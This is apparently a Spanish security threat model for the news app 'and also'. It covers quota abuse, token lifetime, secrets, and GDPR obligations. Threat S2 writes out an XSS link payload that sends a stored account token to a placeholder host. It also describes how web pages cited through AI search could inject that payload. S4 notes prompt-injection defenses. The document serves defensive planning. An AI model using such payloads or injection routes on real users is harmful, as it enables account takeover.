# Seguridad

Modelo de amenazas de and also a 1-12-2026, leído del código. Gravedad: 🔴 alta · 🟠 media · 🟡 baja. Nada de esto contiene secretos; los secretos viven en Cloudflare (Worker) y en GitHub (CLOUDFLARE_API_TOKEN).

## 1. Qué protegemos
1. **El dinero**: 100 USD de créditos de AWS (sin tarjeta detrás), 1.000 créditos/mes de Tavily, saldo de Anthropic (a 0).
2. **Los datos de las personas**: correo, temas (pueden revelar ideología, salud, estudios), bolsillo (lo que leen).
3. **La confianza**: que nadie publique bajo andalso.news ni haga decir a and also algo falso.
4. **Los secretos**: claves de Anthropic, Bedrock y Tavily; código maestro; token de Cloudflare en GitHub.

## 2. Amenazas, controles actuales y lo que falta

| # | Amenaza | Gravedad | Control hoy | Falta |
|---|---|---|---|---|
| S1 | **Abuso de cupos y cuentas en serie**: altas abiertas, sin captcha ni verificación de correo; 12 intentos/h por IP; 5 preguntas/día por cuenta; tope global de 300 preguntas/día de cuentas. **300 × ~0,11 USD ≈ 33 USD al día**: un abuso sostenido agotaría los créditos de AWS en 3 días. | 🔴 | Cupo por cuenta y global en el DO; tope de 100 USD de AWS; 0 USD en Anthropic | Activar **Turnstile** (código listo: falta clave pública en `TURNSTILE_SITEKEY` y secreto `TURNSTILE_SECRET`); **bajar `cupo_cuentas_dia` a ~40** desde `/cfg` hasta tener Turnstile + verificación; tope diario de gasto en USD (no solo total); alerta por correo al pasar el 50 % diario. |
| S2 | **XSS por enlaces**: las URL que devuelve la IA (o que trae un tema sincronizado) se pintan con `href="${esc(u)}"`. `esc` escapa comillas pero no impide `javascript:`. Una página que la IA cite (inyección vía Tavily) podría colar `javascript:fetch('//x/?'+localStorage.aa_codigo)`; al pulsar, roba el token de la cuenta. La página pública `/n/:id` del Worker hace lo mismo con las fuentes de la noticia publicada (lo controla quien publica). | 🔴 | `rel="noopener"`; el bolsillo sí valida `^https?://` en el servidor | `urlSegura()` en todos los `href`/`src` externos (app y `paginaNoticia`); validar `url` en `anadeBloque` y al recibir temas; **Content-Security-Policy** en `mesa/index.html` (meta) y en las páginas del Worker (`script-src 'self'` + hashes, `connect-src` a api.andalso.news y Commons). |
| S3 | **IA gratis para cualquiera (M1)**: el Worker reenvía el cuerpo de mensajes. Las cuentas están acotadas (1 mensaje, ≤16.000 caracteres, debe contener `<json>`, sistema del servidor) pero pueden pedir cualquier cosa con «<json>» dentro. Invitados: sin restricción de contenido. | 🟠 | Cupos; `max_tokens` ≤ 5.000 para cuentas; solo herramientas `web_search` | Rutas por tarea con prompts en el servidor (P3). |
| S4 | **Inyección desde la web** (prompt injection) | 🟠 | Resultados de Tavily envueltos en `<resultados_web>` con aviso en el sistema; salida limitada a JSON | Tras M1/M9: validar el JSON con esquema, recortar longitudes y aceptar solo URL `https` (S2). |
| S5 | **Tokens que no caducan**: el token de cuenta (32 caracteres) vale para siempre, vive en `localStorage` y la extensión lo copia (`puente.js`) a su almacenamiento. Cambiar la contraseña no existe; borrar la cuenta sí lo invalida. | 🟠 | Token aleatorio de 190 bits; `/cuenta/borrar` lo elimina | Sesiones en D1 con caducidad (p. ej. 90 días) y «cerrar sesión en todos los dispositivos»; cambio y recuperación de contraseña (M14). |
| S6 | **Fuerza bruta de contraseñas** | 🟡 | PBKDF2-SHA256 100.000 vueltas (máximo de Workers), sal propia, 12 intentos/h por IP | Límite por cuenta además de por IP (ataques repartidos); comparación en tiempo constante del hash. |
| S7 | **Escritura ajena**: `PUT /i/:id` permite a cualquier código cambiar la imagen de vista previa de **cualquier** pieza `/p` (no comprueba dueño); `GET /c/:hash` y `POST /r/:id` escriben en KV. | 🟡 | Requieren código (salvo `/r`, con cupo) | Comprobar dueño en `/i` o retirar las rutas heredadas si no se usan (D12). |
| S8 | **Agotar KV** (1.000 escrituras/día): con un código válido se pueden forzar escrituras (`/temas` 50 por petición, `/bolsillo`) y dejar sin servicio a todos. | 🟠 | — | Cupo de escrituras por código en el DO; mover lo que más escribe a D1 (P5). |
| S9 | **Secretos** | 🟡 | En Cloudflare (`keep_vars`), nunca en el repo; `/diag` solo con maestro | El token de Cloudflare en GitHub tiene permisos amplios (DNS, rutas, correo): crear uno solo para publicar el Worker y otro, aparte, para los workflows de dominio y correo; rotar la clave de Bedrock (de larga duración) cada 90 días. `correo.yml` mete `inputs.accion` directamente en el script (`${{ }}`): pasarlo por `env` (solo pueden lanzarlo quienes tienen escritura, riesgo bajo). |
| S10 | **El Worker se publica solo** al hacer push a `main` en `proxy/**`: un cambio sin revisar llega a producción. | 🟠 | Comprobación posterior (responde y pide código) | Protección de rama `main` con PR obligatorio; prueba previa (D7). |
| S11 | **Extensión**: `seleccion.js` se inyecta en todas las webs (`<all_urls>`); usa Shadow DOM cerrado y solo envía al pulsar. | 🟡 | Permisos mínimos (`activeTab`, host solo api.andalso.news) | Mantener sin `eval` ni HTML remoto; revisar antes de la Chrome Web Store. |
| S12 | **Fotos de personas** (norma del proyecto) | 🟡 | Filtro de personas en el cliente con Commons | Lista de categorías bloqueadas en el filtro; prueba automática. |

## 3. Datos personales y RGPD

| Dato | Base | Dónde | Encargados |
|---|---|---|---|
| Correo y hash de contraseña | contrato (cuenta) | Cloudflare KV (global) | Cloudflare |
| Temas y bolsillo | contrato | Cloudflare KV; navegador | Cloudflare |
| Preguntas y textos enviados a la IA | contrato | No se guardan en nuestro servidor (salvo `/c` 3 días, heredado) | AWS Bedrock (perfil `eu.`, datos en la UE), Tavily (EE. UU.), Anthropic (EE. UU., hoy apagado), Cloudflare |
| Eventos de uso | interés legítimo | DO, contadores por día sin identificar | Cloudflare |

Lo que falta:
1. **Registro de actividades de tratamiento** y lista de encargados con sus acuerdos (DPA): AWS y Cloudflare los incluyen en sus condiciones; **Tavily** hay que comprobarlo; transferencias a EE. UU. (Tavily, Anthropic) bajo el Marco de Privacidad UE-EE. UU. o cláusulas tipo: verificar.
2. **Portabilidad**: botón «Descargar mis datos» (JSON de temas y bolsillo). Es barato: `GET /temas` + `GET /bolsillo`.
3. **Borrado** desde la app: ya existe (`/cuenta/borrar`). Falta borrar también noticias publicadas (`n:`) del autor; hoy quedan hasta un año.
4. **Plazo de conservación** de cuentas inactivas (p. ej. aviso a los 18 meses y borrado a los 24) y decirlo en `privacidad.html`.
5. Mantener el perfil `eu.` de Bedrock aunque `global.` sea un 10 % más barato, salvo decisión expresa del fundador (cambia dónde se procesan los datos).
6. Menores: decir en la política la edad mínima (14 años en España para consentir).

## 4. Revisión periódica
- Cada mes: `/stats` (altas y llamadas anómalas), gasto de AWS y créditos de Tavily, dependencias de la extensión.
- Cada cambio del Worker: repasar esta tabla.
